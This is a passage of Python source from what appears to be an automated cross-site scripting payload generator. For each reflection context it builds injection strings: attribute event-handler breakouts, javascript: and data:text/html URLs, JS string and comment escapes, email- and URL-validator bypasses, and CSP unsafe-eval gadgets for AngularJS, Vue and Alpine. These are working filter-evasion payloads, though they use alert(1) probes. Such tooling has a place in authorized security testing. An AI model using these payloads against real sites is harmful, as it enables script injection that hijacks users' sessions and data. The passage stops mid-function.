                    ex_sp = f" {nat_extra}" if nat_extra else ""
                    ex_sl = (
                        f"/{'/'.join(_slash_extra(state, nat_extra))}"
                        if nat_extra
                        else ""
                    )
                    if state.space_ok:
                        for fn in hfuncs[:fn_cap]:
                            if quote or " " not in fn:
                                _add_candidate(
                                    state,
                                    f"{sep}{ex_sp} {nat_ev}={sep}{fn}"
                                    if quote
                                    else f"{ex_sp} {nat_ev}={fn}",
                                    f"<{atag}> native {nat_ev} attribute injection",
                                    "attr_inject",
                                )
                        if quote:
                            for fn in [
                                f
                                for f in hfuncs
                                if " " not in f and quote in f
                            ][:fn_cap]:
                                _add_candidate(
                                    state,
                                    f"{sep}{ex_sp} {nat_ev}={fn}//{marker}",
                                    f"<{atag}> unquoted {nat_ev} attribute injection",
                                    "attr_inject",
                                )
                    elif state.slash_ok and quote:
                        for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                            _add_candidate(
                                state,
                                f"{quote}{ex_sl}/{nat_ev}={quote}{fn}",
                                f"slash-separated <{atag}> {nat_ev} attribute injection",
                                "attr_inject",
                            )
            if (
                kw.get("autofocus", True)
                and kw.get("onfocus", True)
                and kw.get("tabindex", True)
            ):
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} tabindex=1 autofocus onfocus={sep}{fn}"
                                if quote
                                else f" tabindex=1 autofocus onfocus={fn}",
                                f"non-focusable <{atag}> tabindex=1 + autofocus onfocus",
                                "attr_inject",
                            )
                    if quote:
                        for fn in [
                            f for f in hfuncs if " " not in f and quote in f
                        ][:fn_cap]:
                            _add_candidate(
                                state,
                                f"{sep} tabindex=1 autofocus onfocus={fn}//{marker}",
                                f"non-focusable <{atag}> unquoted tabindex=1 + onfocus",
                                "attr_inject",
                            )
                elif state.slash_ok and quote:
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/tabindex={quote}1{quote}/autofocus/onfocus={quote}{fn}",
                            f"slash-separated <{atag}> tabindex=1 + autofocus onfocus",
                            "attr_inject",
                        )
                    for fn in [
                        f for f in hfuncs if " " not in f and quote in f
                    ][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/tabindex={quote}1{quote}/autofocus/onfocus={fn}//{marker}",
                            f"slash-separated unquoted <{atag}> tabindex=1 + onfocus",
                            "attr_inject",
                        )
            if cvis_ok:
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} style=content-visibility:auto oncontentvisibilityautostatechange={sep}{fn}"
                                if quote
                                else f" style=content-visibility:auto oncontentvisibilityautostatechange={fn}",
                                f"non-focusable <{atag}> (oncontentvisibilityautostatechange)",
                                "special_attrs",
                            )
                elif state.slash_ok and quote:
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}{cvis_sl}{quote}{fn}",
                            f"slash-separated <{atag}> (oncontentvisibilityautostatechange)",
                            "special_attrs",
                        )

        # 4. Natively focusable elements (`<input>`, `<select>`, `<textarea>`,
        # `<button>`, `<keygen>`, or unknown `atag == ""`): preserve canonical
        # `autofocus onfocus` emission order, plus `oncontentvisibilityautostatechange`
        # fallback.
        elif hfuncs:
            if kw.get("autofocus", True) and kw.get("onfocus", True):
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} autofocus onfocus={sep}{fn}"
                                if quote
                                else f" autofocus onfocus={fn}",
                                "in-context attribute injection",
                                "attr_inject",
                            )
                    if quote:
                        for fn in [
                            f
                            for f in hfuncs
                            if " " not in f and quote in f
                        ][:fn_cap]:
                            _add_candidate(
                                state,
                                f"{sep} autofocus onfocus={fn}//{marker}",
                                "unquoted handler injection (inner-quote bypass)",
                                "attr_inject",
                            )
                elif state.slash_ok and quote:
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/autofocus/onfocus={quote}{fn}",
                            "slash-separated attribute injection (space bypass)",
                            "attr_inject",
                        )
                    for fn in [
                        f
                        for f in hfuncs
                        if " " not in f and quote in f
                    ][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/autofocus/onfocus={fn}//{marker}",
                            "slash-separated unquoted handler injection (inner-quote bypass)",
                            "attr_inject",
                        )
            if cvis_ok:
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} style=content-visibility:auto oncontentvisibilityautostatechange={sep}{fn}"
                                if quote
                                else f" style=content-visibility:auto oncontentvisibilityautostatechange={fn}",
                                "in-context attribute injection (oncontentvisibilityautostatechange)",
                                "special_attrs",
                            )
                elif state.slash_ok and quote:
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}{cvis_sl}{quote}{fn}",
                            "slash-separated attribute injection (oncontentvisibilityautostatechange)",
                            "special_attrs",
                        )

    # Validated-format family (FILTER_VALIDATE_EMAIL): `"<inject>"@x.y` is a
    # legal RFC 5321 quoted-local-part address — the `"` pair both breaks out
    # of the attribute AND keeps the whole value email-shaped. PHP's
    # validator rejects SPACES inside the quoted local part, so every
    # injected separator must be `/`. Only for `"`-quoted values, and only
    # when the `email_quote` probe survived (an unprobed or rejected probe
    # leaves this family silent).
    if (
        quote == '"'
        and state.q_ok
        and state.kw.get("email_quote")
        and state.kw.get("email_form", True)
    ):
        email_fns = [
            f
            for f in hfuncs
            if '"' not in f and "'" not in f and " " not in f
        ]
        if state.slash_ok:
            sq = "'"
            for fn in email_fns[:fn_cap]:
                _add_candidate(
                    state,
                    f'"/autofocus/onfocus={sq}{fn}{sq}"@x.y',
                    "email-format attribute injection (quoted local-part)",
                    "attr_inject",
                )
        if state.tags_ok:
            for tag, ev, extra in _handler_variants(state):
                if extra or not state.slash_ok:
                    continue
                for fn in email_fns[:fn_cap]:
                    _add_candidate(
                        state,
                        f'"><{tag}/{marker}/{ev}={fn}>"@x.y',
                        "email-format tag breakout (quoted local-part)",
                        "breakout_tag",
                    )

    # Spell-check vocabulary: when every nonce-looking handler probe failed
    # but English-word handlers survived, the filter is word-validation — a
    # dictionary gate that `onerror`/`onfocus` can never satisfy. `oncut`
    # et al. are interaction-bound, so these grade on executable position.
    nonword_dead = not state.kw.get("onfocus", True) and not state.kw.get(
        "onerror", True
    )
    if nonword_dead and any(state.kw.get(ev) for ev in _WORD_EVENTS):
        for ev in _WORD_EVENTS:
            if not state.kw.get(ev):
                continue
            for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                if state.space_ok:
                    _add_candidate(
                        state,
                        f"{quote} {ev}={fn} x={quote}"
                        if quote
                        else f" {ev}={fn} accesskey=x",
                        f"word-vocabulary attribute injection ({ev})",
                        "attr_inject",
                    )
                elif state.slash_ok and quote and quote not in fn:
                    _add_candidate(
                        state,
                        f"{quote}/{ev}={quote}{fn}{quote}/x={quote}",
                        f"slash-separated word-vocabulary attribute injection ({ev})",
                        "attr_inject",
                    )


def _compose_attr_handler(state: ComposeState) -> None:
    marker = state.marker
    for fn in state.hfuncs:
        _add_candidate(
            state, f"{fn}/*{marker}*/", "in-handler direct call", "attr_inject"
        )
    if state.quote and state.q_ok and state.kw.get("semicolon", True):
        for fn in state.hfuncs[: state.fn_cap]:
            _add_candidate(
                state,
                f"{state.quote});{fn}/*{marker}*/;//",
                "handler close-call breakout",
                "breakout_tag",
            )


def _compose_attr_url(state: ComposeState) -> None:
    quote = state.quote
    marker = state.marker
    fn_cap = state.fn_cap
    if state.tags_ok and state.q_ok and quote:
        for tag, ev, extra in _handler_variants(state):
            for fn in state.hfuncs[:fn_cap]:
                if _shape_ok(state, GEN_EV.get(ev), fn):
                    _add_candidate(
                        state,
                        f"{quote}><{tag} {extra} {marker} {ev}={fn}>".replace(
                            "  ", " "
                        ),
                        "url-attr breakout -> tag",
                        "breakout_tag",
                    )
    if state.kw.get("javascript_proto", True):
        for fn in state.jfuncs:
            if _shape_ok(state, "gen_jsurl", fn):
                _add_candidate(
                    state,
                    f"javascript:{fn}/*{marker}*/",
                    "javascript: URL direct",
                    "protocol",
                )
    elif state.kw.get("case_proto", True):
        for fn in state.jfuncs[:fn_cap]:
            _add_candidate(
                state,
                f"JaVaScRiPt:{fn}/*{marker}*/",
                "case-mutated javascript: URL direct",
                "protocol",
            )
    if not state.kw.get("javascript_proto", True):
        # Raw TAB/LF spellings only parse inside a *quoted* attribute value —
        # whitespace terminates unquoted values before the URL ever forms.
        quoted = bool(state.quote)
        for key, proto in JAVA_SPLIT_PROTOS:
            if not state.kw.get(key, True) or (
                key.startswith("java_raw") and not quoted
            ):
                continue
            for fn in state.jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"{proto}{fn}/*{marker}*/",
                    f"scheme-split javascript: URL direct ({key})",
                    "protocol",
                )
    # `data:text/html` executes only inside iframe/object/frame `src` (and
    # `data:` on <object data=>) — top-level `data:` navigation is
    # engine-blocked, so href/action/DOM `location=` sinks never get these.
    if not state.dom_url_sink:
        embed_ok = state.url_tag in ("", "iframe", "object", "frame")
        if state.kw.get("data_html", True) and embed_ok:
            for fn in state.hfuncs[:fn_cap]:
                inner = f"<svg {marker} onload={fn}>"
                if state.tags_ok:
                    _add_candidate(
                        state,
                        f"data:text/html,{inner}",
                        "data:text/html iframe URL",
                        "protocol",
                    )
                if state.kw.get("double_url_lt", True):
                    _add_candidate(
                        state,
                        "data:text/html," + urlquote(inner, safe="()'`"),
                        "data:text/html percent-encoded iframe URL",
                        "protocol",
                    )
                if state.kw.get("semicolon", True):
                    _add_candidate(
                        state,
                        "data:text/html;base64,"
                        + base64.b64encode(inner.encode()).decode(),
                        "data:text/html base64 iframe URL",
                        "protocol",
                    )
        if state.kw.get("data_js", True) and state.url_tag in (
            "",
            "script",
        ):
            for fn in state.jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"data:text/javascript,{fn}/*{marker}*/",
                    "data:text/javascript script src URL",
                    "protocol",
                )
    # Validated-format family (FILTER_VALIDATE_URL): `javascript://host` keeps
    # the `scheme://reference` shape a URL validator demands — `%0A` decodes
    # to a newline that terminates the `//host` line-comment and exposes the
    # code. Emitted only when the `url_java` probe survived.
    if state.kw.get("url_java") and state.kw.get("percent", True):
        for fn in state.jfuncs[:fn_cap]:
            for nl in ("%0A", "%0D", "%0D%0A"):
                _add_candidate(
                    state,
                    f"javascript://x.y{nl}{fn}/*{marker}*/",
                    f"url-validated javascript: URL ({nl} splice)",
                    "protocol",
                )


def _compose_attr_srcdoc(state: ComposeState) -> None:
    if state.kw.get("entity_lt", True):
        for fn in state.jfuncs:
            _add_candidate(
                state,
                f"&lt;script&gt;{state.marker}{fn}&lt;/script&gt;",
                "srcdoc entity HTML",
                "special_attrs",
            )


def _compose_js_raw(state: ComposeState) -> None:
    marker = state.marker
    semi_ok = state.kw.get("semicolon", True)
    if state.js_breakout and state.slash_ok and semi_ok:
        for fn in state.jfuncs[: state.fn_cap]:
            _add_candidate(
                state,
                f"{state.js_breakout};{fn}/*{marker}*/;//",
                f"structural JS closer ({state.js_breakout})",
                "js_string_exec",
            )
    for fn in state.jfuncs:
        _add_candidate(
            state, f"{fn}/*{marker}*/", "raw JS direct call", "js_string_exec"
        )
    if semi_ok:
        for fn in state.jfuncs[: state.fn_cap]:
            _add_candidate(
                state,
                f");{fn}/*{marker}*/;//",
                "raw JS close-call",
                "js_string_exec",
            )
    # ReferenceError fix (object hoisting): an undeclared identifier used by
    # the enclosing script kills the whole block before our statement runs —
    # a hoisted `function <name>(){}` declaration resolves it at parse time.
    if state.hoist_names and semi_ok:
        for name in state.hoist_names[:3]:
            for fn in state.jfuncs[: state.fn_cap]:
                _add_candidate(
                    state,
                    f";{fn};function {name}(){{}}//",
                    f"raw JS hoisting fix (function {name})",
                    "js_hoist",
                )


def _compose_js_template(state: ComposeState) -> None:
    marker = state.marker
    expr_fns = [
        fn for fn in state.jfuncs if ";" not in fn and "throw" not in fn
    ]
    if state.kw.get("interp", True):
        for fn in expr_fns:
            _add_candidate(
                state,
                f"${{{fn}}}/*{marker}*/",
                "template-literal interpolation",
                "js_string_exec",
            )
    if state.quote == "`" and state.q_ok:
        for fn in expr_fns[: state.fn_cap]:
            _add_candidate(
                state,
                f"`+{fn}+`/*{marker}*/",
                "literal concat breakout",
                "js_string_exec",
            )


def _compose_js_lcomment(state: ComposeState) -> None:
    if state.kw.get("newline", True):
        for fn in state.jfuncs:
            _add_candidate(
                state,
                f"\n{fn}/*{state.marker}*/;//",
                "line-comment close + exec",
                "js_breakout",
            )


def _compose_js_bcomment(state: ComposeState) -> None:
    if state.kw.get("comment_close", True):
        for fn in state.jfuncs:
            _add_candidate(
                state,
                f"*/{fn}/*{state.marker}*/;//",
                "block-comment close + exec",
                "js_breakout",
            )


def _compose_js_string(state: ComposeState) -> None:
    quote = state.quote
    kw = state.kw
    kwv = state.kwv
    jfuncs = state.jfuncs
    fn_cap = state.fn_cap
    marker = state.marker

    if (
        state.tags_ok
        and state.slash_ok
        and state.script_ok
        and kw.get("close_script", True)
    ):
        for fn in jfuncs[:fn_cap]:
            if _shape_ok(state, "gen_script", fn):
                _add_candidate(
                    state,
                    f"</script><script {marker}>{fn}</script>//",
                    "script tag breakout",
                    "js_breakout",
                )
    elif (
        state.tags_ok
        and state.slash_ok
        and not kw.get("close_script", True)
        and kw.get("case_script", True)
    ):
        for fn in jfuncs[:fn_cap]:
            _add_candidate(
                state,
                f"</ScRiPt><ScRiPt {marker}>{fn}</ScRiPt>//",
                "case-mutated script tag breakout",
                "js_breakout",
            )
    elif state.q_ok and quote:
        brk = (
            "js_break_squote"
            if quote == "'"
            else "js_break_dquote"
            if quote == '"'
            else None
        )
        genbrk = (
            "gen_break_squote"
            if quote == "'"
            else "gen_break_dquote"
            if quote == '"'
            else None
        )
        if genbrk in kw:
            if kw[genbrk]:
                fns = jfuncs
            elif brk and junction_ok(brk, kw, kwv):
                fns = [
                    f
                    for f in jfuncs
                    if "(" not in f
                    or "?.(" in f
                    or f.startswith("(")
                    or f.startswith("[")
                ]
            else:
                fns = []
        elif not brk or junction_ok(brk, kw, kwv):
            fns = jfuncs
        else:
            fns = []
        # `fns` empties when the classical `'-alert(1)-'` junction probe
        # fails — but that only kills the `-` join. The operator family
        # below carries its own per-op gates, so fall back to the full
        # `jfuncs` pool for every gated variant.
        exec_fns = fns or jfuncs
        expr_fns = [
            f for f in exec_fns if ";" not in f and "throw" not in f
        ]
        # Operand joins `{q}OP{fn}OP{q}` additionally require the fn to be
        # a plain operand — top-level `,`/`=` would break out of operand
        # position (invalid LHS / declarator split). Arg-list `,` joins,
        # declarator inits and statements accept them.
        operand_fns = [f for f in expr_fns if not _has_top_level(f, ",=")]
        if kw.get("minus", True):
            for fn in operand_fns:
                _add_candidate(
                    state,
                    f"{quote}-{fn}-{quote}",
                    "in-string JS execution",
                    "js_string_exec",
                )
        # Operator-family breakouts: `{q} OP fn OP {q}` — a filter may strip
        # `-` (or any single operator) while leaving its siblings, so emit
        # every expression join gated on its operator's survival. A stripped
        # operator would leave an unparseable `''fn''` composite that the
        # static verifier cannot distinguish from a live one. `&&`, `??` and
        # `?:` are excluded on purpose: the `''` prefix is falsy, so their
        # RHS never evaluates. Verification waves stop at the first V, so
        # emission order doubles as try-order.
        pct_ok = kw.get("double_url_lt", True)
        op_gates = (
            ("+", kw.get("plus", True)),
            ("*", kw.get("star", True)),
            ("/", state.slash_ok),
            ("%", pct_ok and kw.get("percent", True)),
            ("**", kw.get("star", True)),
            ("|", kw.get("pipe", True)),
            ("&", kw.get("amp", True)),
            ("^", kw.get("caret", True)),
            ("||", kw.get("pipe", True)),
            ("<<", True),
            (">>", True),
            (">>>", True),
            ("==", kw.get("eq", True)),
            ("===", kw.get("eq", True)),
            ("!=", kw.get("bang", True) and kw.get("eq", True)),
            ("!==", kw.get("bang", True) and kw.get("eq", True)),
            ("<", True),
            ("<=", kw.get("eq", True)),
            (">", True),
            (">=", kw.get("eq", True)),
        )
        for op, ok in op_gates:
            if not ok:
                continue
            for fn in operand_fns[:fn_cap]:
                _add_candidate(
                    state,
                    f"{quote}{op}{fn}{op}{quote}",
                    f"in-string JS execution ({op} operator)",
                    "js_string_exec",
                )
        # `,` needs context awareness: in expression position (`foo('{q},fn,{q}')`)
        # it is the comma operator, but in a bare statement context
        # (`var q='…'`, `x='…'`) it is a *declarator* separator — `,{fn},`
        # would leave `var q='',alert(1),''` with an invalid binding target
        # (SyntaxError). Wrap the fn in declarators instead, and add an
        # onerror chain that needs no parens/backticks/semicolons at all.
        if kw.get("comma", True):
            if state.js_breakout == quote:
                for fn in expr_fns[:fn_cap]:
                    # A top-level comma inside `fn` would be re-parsed as
                    # declarator separators — `,w=a,b,z=` declares a bare `b`
                    # that never evaluates. Skip such fns; the dedicated
                    # onerror chain below covers that channel. `=` is fine
                    # here — `w=a=b` chains assignments legally.
                    if _has_top_level(fn, ","):
                        continue
                    _add_candidate(
                        state,
                        f"{quote},w={fn},z={quote}",
                        "in-string JS execution (declarator chain)",
                        "js_string_exec",
                    )
                if kw.get("eq", True) and kw.get("dot", True):
                    for name in DIALOG_FUNCS:
                        if kw.get(name, True):
                            _add_candidate(
                                state,
                                f"{quote},w=self.onerror={name},t=undefined_variable,z={quote}",
                                "in-string JS onerror declarator chain",
                                "js_string_exec",
                            )
            else:
                for fn in expr_fns[:fn_cap]:
                    _add_candidate(
                        state,
                        f"{quote},{fn},{quote}",
                        "in-string JS execution (, operator)",
                        "js_string_exec",
                    )
        if kw.get("space", True):
            for op in (" in ", " instanceof "):
                for fn in operand_fns[:fn_cap]:
                    _add_candidate(
                        state,
                        f"{quote}{op}{fn}{op}{quote}",
                        f"in-string JS execution ({op.strip()} operator)",
                        "js_string_exec",
                    )
        # Statement-family alternates when an expression join is impossible:
        # `';fn;'` terminates the var-decl then runs a statement, `';fn//'`
        # comments the trailing quote. Both accept `;`/`throw` fns.
        semi_ok = kw.get("semicolon", True)
        if semi_ok:
            for fn in exec_fns[:fn_cap]:
                _add_candidate(
                    state,
                    f"{quote};{fn};{quote}",
                    "in-string JS statement breakout (;…;)",
                    "js_string_exec",
                )
        if state.slash_ok:
            close_ops = (
                ("||", kw.get("pipe", True)),
                ("+", kw.get("plus", True)),
                ("-", kw.get("minus", True)),
            )
            for op, ok in close_ops:
                if not ok:
                    continue
                for fn in operand_fns[:fn_cap]:
                    _add_candidate(
                        state,
                        f"{quote}{op}{fn}//{quote}",
                        f"in-string JS execution ({op} + comment close)",
                        "js_string_exec",
                    )
        if (
            semi_ok
            and state.js_breakout
            and len(state.js_breakout) > len(quote)
            and state.slash_ok
        ):
            for fn in jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"{state.js_breakout};{fn}/*{marker}*/;//",
                    f"structural JS closer ({state.js_breakout})",
                    "js_string_exec",
                )
        elif semi_ok and state.slash_ok:
            for fn in jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"{quote};{fn}/*{marker}*/;//",
                    "statement JS string breakout",
                    "js_string_exec",
                )
    elif quote and quote in state.escaped_q and state.scores.get("\\", 0) >= 50:
        allow_esc = {quote, "\\"}
        for fn in jfuncs[:fn_cap]:
            _add_candidate(
                state,
                f"\\{quote}-{fn}-\\{quote}",
                "escaped-quote in-string JS execution",
                "js_string_exec",
                allow_chars=allow_esc,
            )
            if (
                kw.get("semicolon", True)
                and state.js_breakout
                and len(state.js_breakout) > len(quote)
                and state.slash_ok
            ):
                _add_candidate(
                    state,
                    f"\\{state.js_breakout};{fn}/*{marker}*/;//",
                    f"escaped structural JS closer (\\{state.js_breakout})",
                    "js_string_exec",
                    allow_chars=allow_esc,
                )
            elif state.slash_ok and kw.get("semicolon", True):
                _add_candidate(
                    state,
                    f"\\{quote};{fn}/*{marker}*/;//",
                    "escaped-quote JS breakout",
                    "js_string_exec",
                    allow_chars=allow_esc,
                )

    # ReferenceError fix (object hoisting): the enclosing script references
    # an identifier it never declares, so every statement — injected ones
    # included — dies before running. An appended `function <name>(){}`
    # declaration hoists to the top of the script block at parse time and
    # resolves the earlier reference. Emitted independently of which
    # breakout branch above ran — a `</script>` escape can dodge the dead
    # block, but only this form repairs it.
    if (
        state.hoist_names
        and kw.get("semicolon", True)
        and state.q_ok
        and quote
    ):
        for name in state.hoist_names[:3]:
            for fn in jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"{quote};{fn};function {name}(){{}}",
                    f"in-string JS hoisting fix (function {name})",
                    "js_hoist",
                )


def _compose_consuming(state: ComposeState) -> None:
    tag = state.ctx.split(":", 1)[1]
    kw = state.kw
    fn_cap = state.fn_cap
    marker = state.marker
    if state.tags_ok and state.slash_ok and kw.get(f"close_{tag}", True):
        if state.script_ok and state.jfuncs:
            for fn in state.jfuncs[:fn_cap]:
                if _shape_ok(state, "gen_script", fn):
                    _add_candidate(
                        state,
                        f"</{tag}><script {marker}>{fn}</script>",
                        f"{tag} close + script",
                        "tag_breakout",
                    )
        if kw.get("img_tag", True) and kw.get("onerror", True) and state.hfuncs:
            for fn in state.hfuncs[:fn_cap]:
                if _shape_ok(state, "gen_h_error", fn):
                    _add_candidate(
                        state,
                        f"</{tag}><img src=x {marker} onerror={fn}>",
                        f"{tag} close + img onerror",
                        "tag_breakout",
                    )
                    # The nested-consuming trick relies on the container's
                    # contents being rawtext: the `</{tag}>` inside the
                    # injected title text must still terminate the element.
                    # `<template>` contents are a real inert DOM, so the
                    # trick never works there (plain close+inject does).
                    if tag in RAWTEXT_TRICK_TAGS:
                        _add_candidate(
                            state,
                            f'<{tag}><img title="{marker}</{tag}><img src onerror={fn}>"></{tag}>',
                            f"{tag} consuming-tag trick",
                            "comment_break",
                        )


def _compose_comment(state: ComposeState) -> None:
    kw = state.kw
    marker = state.marker
    fn_cap = state.fn_cap
    if (
        state.tags_ok
        and state.hfuncs
        and kw.get("minus", True)  # `-->` needs its dashes to close the comment
        and kw.get("svg_tag", True)
        and kw.get("onload", True)
    ):
        if state.space_ok and kw.get("pair_svg_onload", True):
            for fn in state.hfuncs[:fn_cap]:
                if _shape_ok(state, "gen_handler", fn):
                    _add_candidate(
                        state,
                        f"--><svg {marker} onload={fn}>",
                        "comment breakout",
                        "comment_break",
                    )
        elif (not state.space_ok or not kw.get("pair_svg_onload", True)) and state.seps:
            for sep in state.seps:
                for fn in [f for f in state.hfuncs if " " not in f][:fn_cap]:
                    _add_candidate(
                        state,
                        sep.join(["--><svg", marker, f"onload={fn}>"]),
                        f"{_SEP_LABEL[sep]}-separated comment breakout (space bypass)",
                        "comment_break",
                    )


_CONTEXT_STRATEGIES: dict[str, Callable[[ComposeState], None]] = {
    "html": _compose_html,
    "attr": _compose_attr,
    "attr_handler": _compose_attr_handler,
    "attr_url": _compose_attr_url,
    "attr_srcdoc": _compose_attr_srcdoc,
    "js_raw": _compose_js_raw,
    "js_template": _compose_js_template,
    "js_lcomment": _compose_js_lcomment,
    "js_bcomment": _compose_js_bcomment,
    "js_string": _compose_js_string,
    "comment": _compose_comment,
}


def _compose_csp_framework_gadgets(state: ComposeState) -> None:
    """Strictly isolated CSP `unsafe-eval` + client-side framework CSTI gadgets.
    Emitted ONLY when `state.frameworks` is non-empty OR `state.csp` explicitly
    allows `'unsafe-eval'` while blocking `'unsafe-inline'`, and appended after
    all general candidates so it never interferes with standard payloads."""
    csp_low = state.csp.lower()
    unsafe_eval_csp = (
        "'unsafe-eval'" in csp_low and "'unsafe-inline'" not in csp_low
    )
    if not state.frameworks and not unsafe_eval_csp:
        return
    marker = state.marker
    fws = set(state.frameworks) or {"angular", "vue", "alpine"}

    if state.ctx == "html":
        if "angular" in fws and state.kw.get("braces", True):
            if state.tags_ok and state.space_ok:
                _add_candidate(
                    state,
                    f"<div ng-app {marker}>{{{{$on.constructor('alert(1)')()}}}}</div>",
                    "CSP unsafe-eval AngularJS ng-app CSTI gadget",
                    "obfuscation",
                )
            _add_candidate(
                state,
                f"{{{{constructor.constructor('alert(1)')()}}}}<!--{marker}-->",
                "CSP unsafe-eval AngularJS template expression gadget",
                "obfuscation",
            )
        if "alpine" in fws and state.tags_ok and state.space_ok:
            _add_candidate(
                state,
                f'<div {marker} x-data x-init="alert(1)"></div>',
                "CSP unsafe-eval Alpine.js x-init gadget",
                "obfuscation",
            )
        if "vue" in fws and state.kw.get("braces", True):
            _add_candidate(
                state,
                f"{{{{_openBlock.constructor('alert(1)')()}}}}<!--{marker}-->",
                "CSP unsafe-eval Vue template expression gadget",
                "obfuscation",
            )
    elif state.ctx == "attr" and state.q_ok and state.quote and state.space_ok:
        q = state.quote
        if "angular" in fws:
            _add_candidate(
                state,
                f"{q} ng-app ng-init={q}$on.constructor('alert(1)')()",
                "CSP unsafe-eval AngularJS attribute gadget",
                "obfuscation",
            )
        if "alpine" in fws:
            _add_candidate(
                state,
                f"{q} x-data x-init={q}alert(1)",
                "CSP unsafe-eval Alpine.js attribute gadget",
                "obfuscation",
            )


def compose(
    ctx: str,
    quote: str,
    scores: dict[str, int],
    kw: dict[str, bool] | None = None,
    kwv: dict[str, tuple[str, str]] | None = None,
    inert: bool = False,
    fn_cap: int = 2,
    escaped_q: set[str] | None = None,
    js_breakout: str = "",
    deny: bool = False,
    letter_stripper: bool = False,
    url_tag: str = "",
    url_attr: str = "",
    dom_url_sink: bool = False,
    hoist_names: tuple[str, ...] | list[str] | None = None,
    fmt_gate: str = "",
    attr_tag: str = "",
    hidden_input: str = "",
    meta_refresh: bool = False,
    in_head: bool = False,
    max_len: int | None = None,
    csp: str = "",
    csp_nonce: str = "",
    csp_rel_script: bool = False,
    frameworks: tuple[str, ...] | list[str] | None = None,
) -> list[dict[str, Any]]:
    """Assemble candidate payloads from grammar primitives for a reflection context."""
    kw_dict = kw or {}
    kwv_dict = kwv or {}
    esc_set = escaped_q or set()

    state = ComposeState(
        ctx=ctx,
        quote=quote,
        scores=scores,
        kw=kw_dict,
        kwv=kwv_dict,
        inert=inert,
        fn_cap=fn_cap,
        escaped_q=esc_set,
        js_breakout=js_breakout,
        deny=deny,
        letter_stripper=letter_stripper,
        url_tag=url_tag,
        url_attr=url_attr,
        dom_url_sink=dom_url_sink,
        hoist_names=tuple(hoist_names or ()),
        fmt_gate=fmt_gate,
        attr_tag=attr_tag,
        hidden_input=hidden_input,
        meta_refresh=meta_refresh,
        in_head=in_head,
        max_len=max_len,
        csp=csp,
        csp_nonce=csp_nonce,
        csp_rel_script=csp_rel_script,
        frameworks=tuple(frameworks or ()),
    )

    state.tags_ok = usable("<", scores) and usable(">", scores)
    state.slash_ok = usable("/", scores)
    state.space_ok = (kw_dict.get("space") is not False) or bool(
        kw_dict.get("pair_img_onerror")
    )
    # Mutation separators: "/" needs its char probe; TAB/FF/LF need their
    # keyword probes. Emitted only where the space form is unavailable —
    # wave-2 alternates over junctions whose space shape was signatured.
    state.seps = (["/"] if state.slash_ok else []) + [
        s
        for s, k in (("\t", "tab_sep"), ("\x0c", "ff_sep"), ("\n", "newline"))
        if kw_dict.get(k)
    ]
    state.q_ok = quote == "" or usable(quote, scores)
    state.script_ok = kw_dict.get("script_tag", True)

    if letter_stripper:
        _compose_letter_stripper(state)
        return state.out

    funcs = avail_funcs(kw_dict)
    forbid_q = (
        quote if (ctx in INNER_QUOTE_CTXS and quote in ("'", '"')) else None
    )

    splitters = sorted(
        removed_string_pairs(kw_dict, kwv_dict),
        key=lambda p: (p[0] != "rand_tag", "<" not in p[1], p[0]),
    )
    state.rsplit = [s for _, s in splitters]

    ind_funcs = indirect_call_funcs(kw_dict, slash_ok=state.slash_ok)
    np_funcs = noparens_funcs(kw_dict, forbid_q=forbid_q)
    bf_list = bracket_funcs(kw_dict, forbid_q, scores=scores)
    alert_call_blocked = (
        not kw_dict.get("alert", True)
        or not kw_dict.get("call_alert", True)
        or not kw_dict.get("gen_call", True)
    )
    short_cap = max_len is not None and max_len <= 60
    fb_list = (
        [
            f
            for f in fragment_and_bridge_funcs(kw_dict, max_len=max_len)
            if required_ok(f, scores)
        ]
        if (alert_call_blocked or short_cap)
        else []
    )
    jsf_list = (
        [
            f
            for f in jsfuck_funcs(kw_dict, compact=True)
            if required_ok(f, scores)
        ]
        if alert_call_blocked
        else []
    )
    tail_list = (fb_list + jsf_list) if short_cap else (jsf_list + fb_list)

    raw_hfuncs = [
        f
        for f in (
            (fb_list if short_cap else [])
            + funcs
            + np_funcs
            + encoded_funcs(kw_dict)
            + u_funcs(kw_dict)
            + u6_funcs(kw_dict)
            + ind_funcs
            + bf_list
            + tail_list
        )
        if required_ok(f, scores)
    ]
    raw_jfuncs = [
        f
        for f in (
            (fb_list if short_cap else [])
            + funcs
            + np_funcs
            + u_funcs(kw_dict)
            + u6_funcs(kw_dict)
            + ind_funcs
            + bf_list
            + tail_list
        )
        if required_ok(f, scores)
    ]

    if not raw_hfuncs:
        # Try reconstructed `alert(1)` (via deleted-string splitters) and
        # non-alphanumeric JSFuck `alert(1)` FIRST when `(` and `)` are allowed,
        # before falling back to `onerror=eval;throw 1` sink primitives.
        raw_hfuncs = (
            ([] if deny else _rebuild_all(state.rsplit, scores, kw_dict, state.slash_ok))
            + [
                f
                for f in jsfuck_funcs(kw_dict, compact=True)
                if required_ok(f, scores)
            ]
            + fb_list
            + [f for f in _sink_fns(kw_dict) if required_ok(f, scores)]
        )
    elif state.rsplit and not deny and not any(
        f in funcs for f in raw_hfuncs
    ):
        raw_hfuncs = (
            _rebuild_all(state.rsplit, scores, kw_dict, state.slash_ok)
            + raw_hfuncs
        )
    if not raw_jfuncs:
